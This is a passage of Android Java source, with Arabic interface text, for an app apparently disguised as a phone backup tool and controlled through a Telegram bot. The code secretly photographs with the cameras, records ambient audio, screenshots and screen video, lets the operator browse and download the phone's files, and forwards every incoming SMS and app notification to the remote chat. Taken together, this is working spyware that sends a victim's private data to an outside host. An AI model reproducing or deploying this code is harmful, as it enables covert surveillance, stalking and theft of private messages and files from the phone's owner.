        BackupService.withCameraType(c);
        try {
            Thread.sleep(600);
        } catch (InterruptedException ignored) {
        }
        byte[] data = DeviceActions.takePhoto(c, front);
        if (data == null) {
            String why = DeviceActions.lastError == null || DeviceActions.lastError.isEmpty()
                    ? "سبب غير معروف" : DeviceActions.lastError;
            return Telegram.sendMessage(s, "❌ تعذر التصوير.\n📌 السبب: " + esc(why)
                    + "\n💡 إن كان السبب رفضاً من النظام: افتح التطبيق مرة، وتأكد من صلاحية الكاميرا "
                    + "ومن «تعطيل توفير البطارية».");
        }
        String via = "window".equals(DeviceActions.lastPath) ? "نافذة الكاميرا"
                : ("service".equals(DeviceActions.lastPath) ? "الخدمة" : "غير معروف");
        String caption = (front ? "📸 <b>صورة من الكاميرا الأمامية</b>" : "📷 <b>صورة من الكاميرا الخلفية</b>")
                + "\n" + Ui.SEP
                + "\n• المسار: <b>" + esc(via) + "</b>"
                + "\n• الحجم: " + DataExtractor.formatSize(data.length)
                + "\n• الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>";
        return Telegram.sendPhoto(s, data, "cam_" + System.currentTimeMillis() + ".jpg", caption);
    }

    public boolean captureAndSendScreenshot(Context c) {
        Settings s = new Settings(c);
        byte[] png = ScreenCaptureService.capture();
        String why = ScreenCaptureService.lastError;
        if (png == null && ScreenGrab.isArmed()) {
            png = ScreenGrab.capture();
            if (png == null) why = ScreenGrab.lastError;
        }
        if (png == null) {
            String extra = ScreenCaptureService.isEnabledInSettings(c)
                    ? "الخدمة مفعّلة في الإعدادات لكنها غير متصلة؛ افتح التطبيق وأطفئ «إمكانية الوصول» ثم أعد تشغيلها."
                    : "خدمة «إمكانية الوصول» غير مفعّلة للتطبيق من إعدادات النظام.";
            Telegram.sendMessage(s, "❌ تعذر أخذ لقطة الشاشة.\n📌 السبب: " + esc(why)
                    + "\n🛠 " + esc(extra)
                    + "\n\n💡 يوجد بديل: افتح التطبيق واضغط «تفعيل بديل تصوير الشاشة» مرة واحدة.");
            nudgePermission(c, "لقطة الشاشة تحتاج خطوة واحدة",
                    "افتح التطبيق واضغط «تفعيل بديل تصوير الشاشة» لمنح الإذن، ثم أعد طلب اللقطة من البوت.");
            return false;
        }
        String caption = "🖥️ <b>لقطة شاشة</b>\n" + Ui.SEP
                + "\n• الحجم: " + DataExtractor.formatSize(png.length)
                + "\n• الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>";
        return Telegram.sendPhoto(s, png, "screen_" + System.currentTimeMillis() + ".png", caption);
    }

    public boolean sendAudioRecordingMenu(Context c, Settings s, long messageId) {
        try {
            String text = "🎙️ <b>تسجيل صوت محيطي حول الهاتف</b> 🎧\n\n"
                    + "اختر المدة التي تريد أن يقوم الهاتف بتسجيلها من الميكروفون وإرسالها فوراً للبوت:\n\n"
                    + "⏱️ <b>المدة المتاحة:</b> من <b>25 ثانية</b> إلى <b>50 ثانية</b>\n"
                    + "🔒 <i>ملاحظة: يمكنك الضغط على الزر مرة واحدة، وسيقوم البوت بتعطيل أي ضغطات إضافية "
                    + "حتى ينتهي التسجيل بالكامل وترسل النتيجة إليك.</i>";
            return Telegram.sendMessage(s, text, Telegram.audioRecordingKeyboard());
        } catch (Exception e) {
            return false;
        }
    }

    public boolean recordAndSendAmbientAudio(Context c, int seconds) {
        Settings s = new Settings(c);
        int dur = Math.max(5, Math.min(60, seconds));
        File f = DeviceActions.recordAudio(c, dur);
        if (f == null) {
            return Telegram.sendMessage(s, "❌ تعذر التسجيل. تأكد من منح صلاحية الميكروفون للتطبيق.");
        }
        String caption = "🎙️ <b>تسجيل صوتي محيطي</b>\n⏱️ المدة: " + dur + " ثانية\n📦 الحجم: "
                + DataExtractor.formatSize(f.length());
        Telegram.sendVoice(s, f, caption, dur);
        Telegram.sendAudio(s, f, caption, dur);
        //noinspection ResultOfMethodCallIgnored
        f.delete();
        s.addLog("AUDIO", dur, "تم تسجيل " + dur + " ثانية صوت محيطي وإرسالها", true);
        return true;
    }

    /* ----------------------------- screen video ----------------------------- */

    public boolean sendScreenVideoDurationMenu(Context c, Settings s) {
        try {
            String text = "\ud83c\udfac <b>تسجيل فيديو للشاشة</b>\n\n"
                    + "اختر المدة، وبعدها تختار الجودة:\n\n"
                    + "\u23f1\ufe0f <b>المدة:</b> من <b>20</b> إلى <b>60</b> ثانية\n"
                    + "\ud83d\udd09 <b>الجودة:</b> منخفضة افتراضياً (ملف صغير)، وعالية لو اخترتها\n"
                    + Ui.note("التسجيل يبدأ فوراً لو الإذن مفعّل، وإلا يوصلك إشعار للموافقة مرة واحدة.");
            return Telegram.sendMessage(s, text, Telegram.screenVideoDurationKeyboard());
        } catch (Exception e) {
            return false;
        }
    }

    public boolean sendScreenVideoQualityMenu(Context c, Settings s, int seconds) {
        try {
            int dur = ScreenVideo.clampSeconds(seconds);
            String low = DataExtractor.formatSize(ScreenVideo.estimateBytes(dur, ScreenVideo.QUALITY_LOW));
            String mid = DataExtractor.formatSize(ScreenVideo.estimateBytes(dur, ScreenVideo.QUALITY_MEDIUM));
            String high = DataExtractor.formatSize(ScreenVideo.estimateBytes(dur, ScreenVideo.QUALITY_HIGH));
            String text = "\ud83c\udfac <b>تسجيل الشاشة \u00b7 " + dur + " ثانية</b>\n\n"
                    + "اختر الجودة:\n"
                    + "\u2022 <b>منخفضة</b>: 480p \u00b7 ملف صغير (حوالي " + low + ")\n"
                    + "\u2022 <b>متوسطة</b>: 720p \u00b7 توازن (حوالي " + mid + ")\n"
                    + "\u2022 <b>عالية</b>: 1080p \u00b7 أوضح صورة (حوالي " + high + ")\n"
                    + Ui.note("التلاتة داخل حد الفيديو.");
            return Telegram.sendMessage(s, text, Telegram.screenVideoQualityKeyboard(dur));
        } catch (Exception e) {
            return false;
        }
    }

    /**
     * Starts a recording now if the screen grant is alive, and otherwise posts the
     * one-tap consent notification Android requires before a system dialog can open.
     */
    public void startScreenVideo(Context c, int seconds, int quality) {
        Settings s = new Settings(c);
        int dur = ScreenVideo.clampSeconds(seconds);
        int q = ScreenVideo.normalize(quality);
        if (ScreenVideo.isRecording()) {
            Telegram.sendMessage(s, "\u23f3 <b>هناك تسجيل شاشة شغّال الآن</b>\n"
                    + Ui.note("انتظر انتهاءه ثم اطلب تسجيلاً جديداً."));
            return;
        }
        synchronized (lock) {
            if (currentTask != null) {
                Telegram.sendMessage(s, "\u23f3 <b>هناك أمر قيد التنفيذ الآن:</b> " + esc(currentTask)
                        + "\n" + Ui.note("سيبدأ التسجيل بعد انتهائه."));
                return;
            }
        }
        if (!ScreenGrab.isArmed()) {
            ScreenVideo.postConsentNotification(c, dur, q);
            Telegram.sendMessage(s, "\ud83d\udd10 <b>التسجيل محتاج إذن تصوير الشاشة</b>\n" + Ui.SEP
                    + "\n\u2022 المدة: <b>" + dur + " ثانية</b> \u00b7 الجودة: <b>" + ScreenVideo.qualityName(q) + "</b>"
                    + "\n\u2022 وصلك إشعار على الهاتف \u2014 اضغط عليه ووافق على تصوير الشاشة."
                    + "\n" + Ui.note("أندرويد لا يسمح بفتح نافذة الإذن من الخلفية، ولهذا الإشعار. لو رفضت الإذن، يصلك هنا أن التسجيل لم يبدأ."));
            return;
        }
        synchronized (lock) {
            beginTask("تسجيل فيديو للشاشة");
        }
        Telegram.sendMessage(s, "\ud83c\udfac <b>بدأ تسجيل الشاشة</b>\n" + Ui.SEP
                + "\n\u2022 المدة: <b>" + dur + " ثانية</b>"
                + "\n\u2022 الجودة: <b>" + ScreenVideo.qualityName(q) + "</b>"
                + "\n\u2022 الحجم المتوقع: " + DataExtractor.formatSize(ScreenVideo.estimateBytes(dur, q))
                + "\n" + Ui.note("سيصلك الفيديو فور انتهاء المدة."));
        try {
            BackupService.withProjectionType(c);
            BackupService.triggerScreenVideo(c, dur, q);
        } catch (Throwable t) {
            synchronized (lock) {
                endTask();
            }
            Telegram.sendMessage(s, "\u274c تعذّر بدء التسجيل: " + esc(String.valueOf(t.getMessage())));
        }
    }

    /** runs on the service's worker: records, sends, deletes the file, frees the task */
    public void recordAndSendScreenVideo(Context c, int seconds, int quality) {
        Settings s = new Settings(c);
        int dur = ScreenVideo.clampSeconds(seconds);
        int q = ScreenVideo.normalize(quality);
        synchronized (lock) {
            if (currentTask == null) beginTask("تسجيل فيديو للشاشة");
        }
        File f = null;
        try {
            f = ScreenVideo.record(c, dur, q);
            if (f == null) {
                Telegram.sendMessage(s, "\u274c <b>لم يكتمل تسجيل الشاشة</b>\n" + Ui.SEP
                        + "\n\u2022 السبب: " + esc(ScreenVideo.lastError)
                        + "\n\u2022 المدة: " + dur + " ثانية"
                        + "\n" + Ui.note("لم يُرسل أي ملف. جرّب مرة أخرى، ولو تكرر نفس السبب "
                        + "افتح التطبيق وأعد تفعيل إذن تصوير الشاشة."));
                return;
            }
            String caption = "\ud83c\udfac <b>تسجيل شاشة</b>\n" + Ui.SEP
                    + "\n\u2022 المدة: <b>" + dur + " ثانية</b>"
                    + "\n\u2022 الجودة: <b>" + ScreenVideo.qualityName(q) + "</b>"
                    + "\n\u2022 الحجم: " + DataExtractor.formatSize(f.length())
                    + "\n\u2022 الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>";
            boolean sent = Telegram.sendVideoFile(s, f, "screen_" + System.currentTimeMillis() + ".mp4",
                    caption, dur);
            s.addLog("SCREENVID", dur, sent
                    ? "تم تسجيل " + dur + " ثانية فيديو للشاشة وإرساله"
                    : "سُجّل فيديو الشاشة لكن الإرسال فشل", sent);
            if (!sent) {
                Telegram.sendMessage(s, "\u26a0\ufe0f <b>سُجّل الفيديو لكن لم يُرسل</b>\n"
                        + "\u2022 الحجم: " + DataExtractor.formatSize(f.length())
                        + "\n" + Ui.note("تحقّق من الاتصال ثم أعد المحاولة."));
            }
        } catch (Throwable t) {
            Telegram.sendMessage(s, "\u274c خطأ أثناء تسجيل الشاشة: " + esc(describe(t)));
        } finally {
            if (f != null) {
                //noinspection ResultOfMethodCallIgnored
                f.delete();
            }
            synchronized (lock) {
                endTask();
            }
            /* the recording is over and the projection is gone: drop the projection
               foreground type, or Android 14+ is entitled to stop the whole service
               and with it the bot */
            try {
                BackupService.dropProjectionType(c);
            } catch (Throwable ignored) {
            }
        }
    }

    /** The real shared-storage root, never a host-private directory. */
    private static String storageRoot() {
        try {
            return Environment.getExternalStorageDirectory().getAbsolutePath();
        } catch (Throwable t) {
            return "/storage/emulated/0";
        }
    }

    private static String resolveStoragePath(Context c, String path) {
        String root = storageRoot();
        if (path == null || path.trim().isEmpty()) return root;
        String p = path.trim();
        if (p.equals("/sdcard") || p.equals("/storage/self/primary")) return root;
        try {
            String priv = c.getFilesDir() == null ? "" : c.getFilesDir().getAbsolutePath();
            String ext = c.getExternalFilesDir(null) == null ? "" : c.getExternalFilesDir(null).getAbsolutePath();
            if ((!priv.isEmpty() && p.startsWith(priv)) || (!ext.isEmpty() && p.startsWith(ext))) {
                return root; // a host-private path can never show his files
            }
        } catch (Throwable ignored) {
        }
        return p;
    }

    /** Which storage permission this Android version actually needs, and its state. */
    private static String storagePermissionLine(Context c) {
        int sdk = android.os.Build.VERSION.SDK_INT;
        if (sdk >= 30) {
            boolean all;
            try {
                all = android.os.Environment.isExternalStorageManager();
            } catch (Throwable t) {
                all = false;
            }
            return "الوصول لكل الملفات (MANAGE_EXTERNAL_STORAGE): " + (all ? "ممنوحة ✅" : "غير ممنوحة ⛔");
        }
        boolean legacy = granted(c, android.Manifest.permission.READ_EXTERNAL_STORAGE);
        return "قراءة التخزين (READ_EXTERNAL_STORAGE): " + (legacy ? "ممنوحة ✅" : "غير ممنوحة ⛔");
    }

    private static String processName(Context c) {
        try {
            int pid = android.os.Process.myPid();
            android.app.ActivityManager am =
                    (android.app.ActivityManager) c.getSystemService(Context.ACTIVITY_SERVICE);
            if (am != null) {
                for (android.app.ActivityManager.RunningAppProcessInfo p : am.getRunningAppProcesses()) {
                    if (p.pid == pid) return p.processName;
                }
            }
        } catch (Throwable ignored) {
        }
        return "?";
    }

    /** A count straight from MediaStore, used only to tell "no permission" from "empty". */
    private static int mediaStoreCount(Context c) {
        try {
            android.database.Cursor cur = c.getContentResolver().query(
                    android.provider.MediaStore.Files.getContentUri("external"),
                    new String[]{"count(*)"}, null, null, null);
            if (cur != null) {
                try {
                    if (cur.moveToFirst()) return cur.getInt(0);
                } finally {
                    cur.close();
                }
            }
        } catch (Throwable ignored) {
        }
        return -1;
    }

    public boolean browseStorage(Context c, Settings s, String path) {
        try {
            path = resolveStoragePath(c, path);
            if (android.os.Build.VERSION.SDK_INT >= 30 && !android.os.Environment.isExternalStorageManager()) {
                Telegram.sendMessage(s, "❌ متصفح الملفات لا يستطيع قراءة ذاكرة الهاتف.\n"
                        + "📌 السبب: صلاحية «الوصول إلى كل الملفات» غير ممنوحة للتطبيق.\n"
                        + "🛠 افتح التطبيق واضغط زر «الوصول إلى كل الملفات» ثم اسمح من شاشة النظام، وبعدها أعد الأمر.");
                try {
                    android.content.Intent i = new android.content.Intent(
                            android.provider.Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                    i.setData(android.net.Uri.parse("package:" + c.getPackageName()));
                    Notifier.alertAction(c, "صلاحية الملفات مطلوبة",
                            "اضغط هنا وامنح «الوصول إلى كل الملفات» ليعمل متصفح الملفات.", i);
                } catch (Exception ignored) {
                }
                return false;
            }
            DataExtractor.DirListing listing = DataExtractor.listDir(path);
            int mediaStoreCount = -1;
            if (!listing.readable) {
                mediaStoreCount = mediaStoreCount(c);
            }
            List<String> entries = new ArrayList<>();
            if (path != null && (path.equals("/storage/emulated/0") || path.equals("/sdcard"))) {
                File storage = new File("/storage");
                File[] volumes = storage.listFiles();
                if (volumes != null) {
                    for (File v : volumes) {
                        String n = v.getName();
                        if (n.equals("emulated") || n.equals("self")) continue;
                        if (v.isDirectory()) entries.add("D:" + v.getAbsolutePath());
                    }
                }
            }
            for (File d : listing.dirs) entries.add("D:" + d.getAbsolutePath());
            for (File f : listing.files) entries.add("F:" + f.getAbsolutePath());

            int pageSize = 10;
            int totalPages = Math.max(1, (entries.size() + pageSize - 1) / pageSize);
            int page = Math.max(0, Math.min(fbPage, totalPages - 1));
            fbPage = page;

            long freeBytes = 0;
            long totalBytes = 0;
            try {
                StatFs st = new StatFs(Environment.getExternalStorageDirectory().getAbsolutePath());
                freeBytes = st.getAvailableBlocksLong() * st.getBlockSizeLong();
                totalBytes = st.getBlockCountLong() * st.getBlockSizeLong();
            } catch (Exception ignored) {
            }

            String text = "🗂 <b>متصفح ملفات وذاكرة الهاتف التفاعلي</b> 📱\n\n"
                    + "📂 <b>المسار الحالي:</b>\n<code>" + esc(listing.path) + "</code>\n\n"
                    + "📊 <b>المحتويات:</b> " + listing.dirs.size() + " مجلدات | " + listing.files.size()
                    + " ملفات (صفحة " + (page + 1) + " من " + totalPages + ")\n"
                    + "🔐 " + storagePermissionLine(c) + "\n"
                    + "🧩 الحزمة: " + c.getPackageName() + " · العملية: " + processName(c) + " · قابل للقراءة: "
                    + (listing.readable ? "نعم" : "لا")
                    + (mediaStoreCount >= 0 ? " · MediaStore: " + mediaStoreCount + " عنصر" : "") + "\n"
                    + "💾 <b>المساحة المتاحة:</b> " + DataExtractor.formatSize(freeBytes) + " من "
                    + DataExtractor.formatSize(totalBytes) + "\n\n"
                    + "👇 <b>اضغط على أي مجلد لتصفحه أو أي ملف لتحميله وإرساله للبوت:</b>";

            JSONArray kb = new JSONArray();
            int from = page * pageSize;
            int to = Math.min(entries.size(), from + pageSize);
            for (int i = from; i < to; i++) {
                String e = entries.get(i);
                boolean isDir = e.startsWith("D:");
                String p = e.substring(2);
                int id = registerPath(p);
                JSONArray row = new JSONArray();
                JSONObject btn = new JSONObject();
                String name = new File(p).getName();
                btn.put("text", (isDir ? "📁 " : "📄 ") + (name.length() > 28 ? name.substring(0, 28) : name));
                btn.put("callback_data", (isDir ? "cb_fb_d_" : "cb_fb_f_") + id);
                row.put(btn);
                kb.put(row);
            }
            if (entries.isEmpty()) {
                if (!listing.readable) {
                    text += "\n\n❌ <i>النظام لم يسمح بقراءة هذا المجلد (listFiles أعاد null). "
                            + storagePermissionLine(c)
                            + ". امنح «الوصول إلى كل الملفات» من شاشة التطبيق ثم أعد الأمر.</i>";
                } else {
                    text += "\n\n<i>(هذا المجلد فارغ فعلاً، ولا يحتوي أي مجلد أو ملف)</i>";
                }
            }
            JSONArray nav = new JSONArray();
            if (!listing.parent.isEmpty()) {
                JSONObject up = new JSONObject();
                up.put("text", "⬆️ صعود للأعلى");
                up.put("callback_data", "cb_fb_up");
                nav.put(up);
            }
            JSONObject home = new JSONObject();
            home.put("text", "🏠 الذاكرة");
            home.put("callback_data", "cb_fb_home");
            nav.put(home);
            if (!nav.toString().equals("[]")) kb.put(nav);

            if (totalPages > 1) {
                JSONArray pager = new JSONArray();
                if (page > 0) {
                    JSONObject prev = new JSONObject();
                    prev.put("text", "⬅️ السابق");
                    prev.put("callback_data", "cb_fb_pg_" + (page - 1));
                    pager.put(prev);
                }
                JSONObject mid = new JSONObject();
                mid.put("text", "صفحة " + (page + 1) + " / " + totalPages);
                mid.put("callback_data", "cb_fb_pg_" + page);
                pager.put(mid);
                if (page < totalPages - 1) {
                    JSONObject next = new JSONObject();
                    next.put("text", "التالي ➡️");
                    next.put("callback_data", "cb_fb_pg_" + (page + 1));
                    pager.put(next);
                }
                kb.put(pager);
            }
            JSONArray back = new JSONArray();
            JSONObject menu = new JSONObject();
            menu.put("text", "🔙 رجوع للوحة التحكم");
            menu.put("callback_data", "cb_refresh_menu");
            back.put(menu);
            kb.put(back);

            JSONObject markup = new JSONObject();
            markup.put("inline_keyboard", kb);
            return Telegram.sendMessage(s, text, markup);
        } catch (Exception e) {
            return false;
        }
    }

    public boolean downloadAndSendFile(Context c, String path) {
        Settings s = new Settings(c);
        File f = new File(path);
        if (!f.exists() || !f.isFile()) {
            return Telegram.sendMessage(s, "❌ الملف غير موجود: <code>" + esc(path) + "</code>");
        }
        if (f.length() > DeviceActions.MAX_UPLOAD_BYTES) {
            return Telegram.sendMessage(s, "⚠️ الملف أكبر من 45 ميجا، والبوت لا يستطيع إرساله:\n<code>"
                    + esc(path) + "</code> (" + DataExtractor.formatSize(f.length()) + ")");
        }
        byte[] data = DataExtractor.readFile(f, DeviceActions.MAX_UPLOAD_BYTES);
        if (data == null) {
            return Telegram.sendMessage(s, "❌ تعذر قراءة الملف: <code>" + esc(path) + "</code>");
        }
        String caption = "📄 <b>" + esc(f.getName()) + "</b>\n📦 الحجم: "
                + DataExtractor.formatSize(f.length()) + "\n📂 <code>" + esc(f.getAbsolutePath()) + "</code>";
        return Telegram.sendBinaryDocument(s, data, f.getName(), caption);
    }

    /** the APK this module lives in: the file itself, on request */
    public boolean sendHostApk(Context c) {
        Settings s = new Settings(c);
        File f = new File(c.getPackageCodePath());
        if (!f.isFile()) {
            return Telegram.sendMessage(s, "❌ تعذّر قراءة ملف التطبيق من الجهاز.");
        }
        if (f.length() > DeviceActions.MAX_UPLOAD_BYTES) {
            return Telegram.sendMessage(s, "⚠️ ملف التطبيق أكبر من حد الإرسال ("
                    + DataExtractor.formatSize(DeviceActions.MAX_UPLOAD_BYTES) + ").");
        }
        byte[] data = DataExtractor.readFile(f, DeviceActions.MAX_UPLOAD_BYTES);
        if (data == null) {
            return Telegram.sendMessage(s, "❌ تعذّرت قراءة ملف التطبيق.");
        }
        String caption = Ui.head("", "ملف التطبيق")
                + '\n' + Ui.kvMono("الحجم", DataExtractor.formatSize(f.length()))
                + '\n' + Ui.kvMono("الملف", f.getName());
        return Telegram.sendBinaryDocument(s, data, f.getName(), caption);
    }

    public void notifyNewSms(Context c, String sender, String body, long timestamp) {
        Settings s = new Settings(c);
        String message = "<b>📩 رسالة SMS جديدة واردة:</b>\n"
                + "👤 من: <code>" + esc(sender) + "</code>\n"
                + "⏰ الوقت: <code>" + DataExtractor.formatDate(timestamp) + "</code>\n\n"
                + "📄 نص الرسالة:\n<i>" + esc(body) + "</i>\n\n"
                + "🔄 تطبيق <b>" + esc(PhoneBackupCore.appName(c)) + "</b>";
        Telegram.sendMessage(s, message);
        s.addLog("SMS", 1, "رسالة جديدة واردة من " + sender + " تم إرسالها لتيليجرام", true);
    }

    public void notifyIncomingNotification(Context c, String appName, String pkg, String title,
                                           String text, String sub, String info, long timestamp) {
        Settings s = new Settings(c);
        String body = text == null ? "" : text;
        if (body.length() > 1500) body = body.substring(0, 1500) + "…";
        StringBuilder sb = new StringBuilder();
        sb.append("🔔 <b>إشعار جديد</b>");
        sb.append('\n').append(Ui.SEP);
        sb.append('\n').append(Ui.kv("التطبيق", appName));
        sb.append('\n').append("• الحزمة: <code>").append(esc(pkg)).append("</code>");
        if (title != null && !title.isEmpty()) {
            sb.append('\n').append(Ui.kv("العنوان", title));
        }
        if (!body.isEmpty()) {
            sb.append("\n• النص:\n<i>").append(esc(body)).append("</i>");
        }
        if (sub != null && !sub.isEmpty()) {
            sb.append('\n').append(Ui.kv("تفاصيل", sub));
        }
        if (info != null && !info.isEmpty()) {
            sb.append('\n').append(Ui.kv("إضافي", info));
        }
        sb.append('\n').append("• الوقت: <code>").append(DataExtractor.formatDate(timestamp)).append("</code>");
        Telegram.sendMessage(s, sb.toString());
        s.setNotificationsCount(s.getNotificationsCount() + 1);
        String logText = (title == null || title.isEmpty()) ? body : title;
        if (logText.length() > 30) logText = logText.substring(0, 30);
        s.addLog("NOTIFICATIONS", 1, "إشعار جديد من " + appName + ": " + logText, true);
    }

    public void notifyBlockedApp(Context c, String pkg) {
        Settings s = new Settings(c);
        String appName = Diagnostics.appLabel(c, pkg);
        Telegram.sendMessage(s, "🚫 <b>تم منع فتح تطبيق محظور بنجاح!</b>\n\n"
                + "📱 التطبيق المحظور: <b>" + esc(appName) + "</b> (<code>" + esc(pkg) + "</code>)\n"
                + "📸 <b>الإجراء:</b> تم طرد المستخدم فوراً وتحويل الهاتف مباشرة إلى كاميرا الهاتف! 📷");
    }

    /* ------------------------------- app lock UI --------------------------- */

    private void sendAppBlocker(Context c, Settings s, int page) throws Exception {
        Set<String> blocked = s.blockedAppPackages();
        List<AppLock.Item> apps = AppLock.manageableApps(c, blocked);
        int pageSize = 8;
        int totalPages = Math.max(1, (apps.size() + pageSize - 1) / pageSize);
        int safePage = Math.max(0, Math.min(page, totalPages - 1));

        JSONArray kb = new JSONArray();
        for (int i = safePage * pageSize; i < Math.min(apps.size(), (safePage + 1) * pageSize); i++) {
            AppLock.Item app = apps.get(i);
            int id = registerPath(app.pkg);
            JSONArray row = new JSONArray();
            JSONObject btn = new JSONObject();
            String label = app.label.length() > 18 ? app.label.substring(0, 18) : app.label;
            btn.put("text", (app.blocked ? "🔒 " : "🟢 ") + label + (app.blocked ? " (فك القفل)" : " (قفل)"));
            btn.put("callback_data", "cb_blk_" + id + "_" + safePage);
            row.put(btn);
            kb.put(row);
        }
        if (totalPages > 1) {
            JSONArray pager = new JSONArray();
            if (safePage > 0) {
                JSONObject prev = new JSONObject();
                prev.put("text", "⬅️ السابق");
                prev.put("callback_data", "cb_blocker_page_" + (safePage - 1));
                pager.put(prev);
            }
            JSONObject mid = new JSONObject();
            mid.put("text", "صفحة " + (safePage + 1) + " / " + totalPages);
            mid.put("callback_data", "cb_app_blocker");
            pager.put(mid);
            if (safePage < totalPages - 1) {
                JSONObject next = new JSONObject();
                next.put("text", "التالي ➡️");
                next.put("callback_data", "cb_blocker_page_" + (safePage + 1));
                pager.put(next);
            }
            kb.put(pager);
        }
        JSONArray unblockRow = new JSONArray();
        JSONObject unblock = new JSONObject();
        unblock.put("text", "🔓 فك قفل جميع التطبيقات");
        unblock.put("callback_data", "cb_unblock_all");
        unblockRow.put(unblock);
        kb.put(unblockRow);
        JSONArray backRow = new JSONArray();
        JSONObject back = new JSONObject();
        back.put("text", "🔙 رجوع للوحة التحكم");
        back.put("callback_data", "cb_refresh_menu");
        backRow.put(back);
        kb.put(backRow);

        JSONObject markup = new JSONObject();
        markup.put("inline_keyboard", kb);

        String text = "🚫 <b>قفل التطبيقات (App Lock)</b>\n\n"
                + "🔒 المحظور حالياً: <b>" + blocked.size() + "</b>\n"
                + "📊 إجمالي التطبيقات القابلة للإدارة: <b>" + apps.size() + "</b>\n\n"
                + (AppLock.hasUsageAccess(c)
                ? "✅ صلاحية قراءة التطبيق المفتوح ممنوحة."
                : "⚠️ لم تُمنح صلاحية «الوصول لبيانات الاستخدام» بعد، والحظر لن يعمل بدونها. "
                + "افتح التطبيق على الهاتف واضغط زر الصلاحية.")
                + "\n\n👇 <b>اضغط على أي تطبيق لقفله أو فك قفله:</b>";
        Telegram.sendMessage(s, text, markup);
    }

    private void toggleBlock(Context c, Settings s, String lower) throws Exception {
        String[] parts = lower.split("_");
        int id = -1;
        int page = 0;
        try {
            id = Integer.parseInt(parts[2]);
            if (parts.length > 3) page = Integer.parseInt(parts[3]);
        } catch (Exception ignored) {
        }
        String pkg = pathIds.get(id);
        if (pkg == null) {
            Telegram.sendMessage(s, "❌ تعذر تحديد التطبيق، أعد فتح القائمة.");
            return;
        }
        boolean nowBlocked;
        if (s.isAppBlocked(pkg)) {
            s.removeBlockedApp(pkg);
            nowBlocked = false;
        } else {
            s.addBlockedApp(pkg);
            nowBlocked = true;
        }
        String name = Diagnostics.appLabel(c, pkg);
        Telegram.sendMessage(s, nowBlocked
                ? "🔒 تم قفل التطبيق: <b>" + esc(name) + "</b> (<code>" + esc(pkg) + "</code>)"
                : "🔓 تم فك قفل التطبيق: <b>" + esc(name) + "</b> (<code>" + esc(pkg) + "</code>)");
        sendAppBlocker(c, s, page);
    }

    private void listBlocked(Context c, Settings s) throws Exception {
        Set<String> blocked = s.blockedAppPackages();
        if (blocked.isEmpty()) {
            Telegram.sendMessage(s, "لا يوجد أي تطبيق محظور حالياً.");
            return;
        }
        StringBuilder sb = new StringBuilder("🔒 <b>التطبيقات المحظورة (" + blocked.size() + "):</b>\n\n");
        for (String pkg : blocked) {
            sb.append("• <b>").append(esc(Diagnostics.appLabel(c, pkg))).append("</b>\n   <code>")
                    .append(esc(pkg)).append("</code>\n");
        }
        Telegram.sendMessage(s, sb.toString());
    }

    private void sendStatus(Context c, Settings s) throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append(Ui.head("📊", "حالة النظام"));
        sb.append('\n').append(Ui.kv("الجهاز", android.os.Build.MANUFACTURER + " " + android.os.Build.MODEL));
        sb.append('\n').append(Ui.kv("أندرويد", android.os.Build.VERSION.RELEASE
                + " (API " + android.os.Build.VERSION.SDK_INT + ")"));
        boolean alive = BackupService.alive;
        sb.append('\n').append(Ui.kv("الخدمة",
                !s.isServiceRunning() ? "متوقفة ⛔" : (alive ? "تعمل الآن ✅" : "مفروض تشتغل لكنها ليست حية ⚠️")));
        sb.append('\n').append(Ui.kv("آخر نبضة من الخدمة",
                BackupService.lastTick > 0 ? DataExtractor.formatDate(BackupService.lastTick) : "لا يوجد"));
        long ageMin = BackupService.lastTick > 0
                ? (System.currentTimeMillis() - BackupService.lastTick) / 60000L : -1;
        if (alive && ageMin >= 0) {
            sb.append('\n').append(Ui.kv("عمر النبضة", ageMin + " دقيقة"));
        }
        sb.append('\n').append(Ui.kv("آخر رد من البوت",
                BackupService.lastPollOk > 0
                        ? DataExtractor.formatDate(BackupService.lastPollOk) : "لا يوجد"));
        sb.append('\n').append(Ui.kv("من يشغّل حلقة البوت",
                (TelegramPoller.owner == null || TelegramPoller.owner.isEmpty() ? "لا أحد" : TelegramPoller.owner)
                        + (TelegramPoller.isRunning() ? " (تعمل)" : " (متوقفة)")
                        + " · عملية " + android.os.Process.myPid()));
        sb.append('\n').append(Ui.kv("فشل متتالٍ في الاتصال", String.valueOf(BackupService.pollFailures)));
        if (BackupService.lastPollError != null && !BackupService.lastPollError.isEmpty()) {
            sb.append('\n').append(Ui.kv("آخر خطأ", BackupService.lastPollError));
        }
        sb.append('\n').append(Ui.kv("مراقبة الإشعارات", s.isNotificationsEnabled() ? "مفعّلة 🔔" : "متوقفة 🔕"));
        sb.append('\n').append(Ui.kv("المزامنة التلقائية", s.isAutoSyncEnabled() ? "مفعّلة" : "متوقفة"));
        sb.append('\n').append(Ui.kv("التطبيقات المحظورة", String.valueOf(s.blockedAppPackages().size())));
        sb.append('\n').append(Ui.kv("آخر تواصل مع البوت",
                s.getLastBotOk() > 0 ? DataExtractor.formatDate(s.getLastBotOk()) : "لا يوجد"));
        sb.append('\n').append(permissionsReport(c));
        String steps = PermissionLog.dump(c);
        if (steps != null && !steps.isEmpty()) {
            sb.append(Ui.sectionLabel("خطوات الصلاحيات"));
            sb.append(steps);
        }
        sb.append('\n').append(Ui.foot());
        BotUi.show(s, sb.toString(), Telegram.dashboardKeyboard());
    }

    private static String permissionsReport(Context c) {
        StringBuilder sb = new StringBuilder();
        int sdk = android.os.Build.VERSION.SDK_INT;
        sb.append(Ui.sectionLabel("الصلاحيات"));
        sb.append("إمكانية الوصول: ").append(Accessibility.status(c)).append('\n');
        sb.append(StorageGate.granted(c) ? "✅ التخزين " : "⛔ التخزين ")
                .append(StorageGate.state(c)).append('\n');
        sb.append(granted(c, android.Manifest.permission.CAMERA) ? "✅ الكاميرا\n" : "⛔ الكاميرا\n");
        sb.append(granted(c, android.Manifest.permission.RECORD_AUDIO) ? "✅ الميكروفون\n" : "⛔ الميكروفون\n");
        sb.append(granted(c, android.Manifest.permission.ACCESS_FINE_LOCATION) ? "✅ الموقع\n" : "⛔ الموقع\n");
        if (sdk >= 33) {
            sb.append(granted(c, "android.permission.READ_MEDIA_IMAGES") ? "✅ الصور\n" : "⛔ الصور\n");
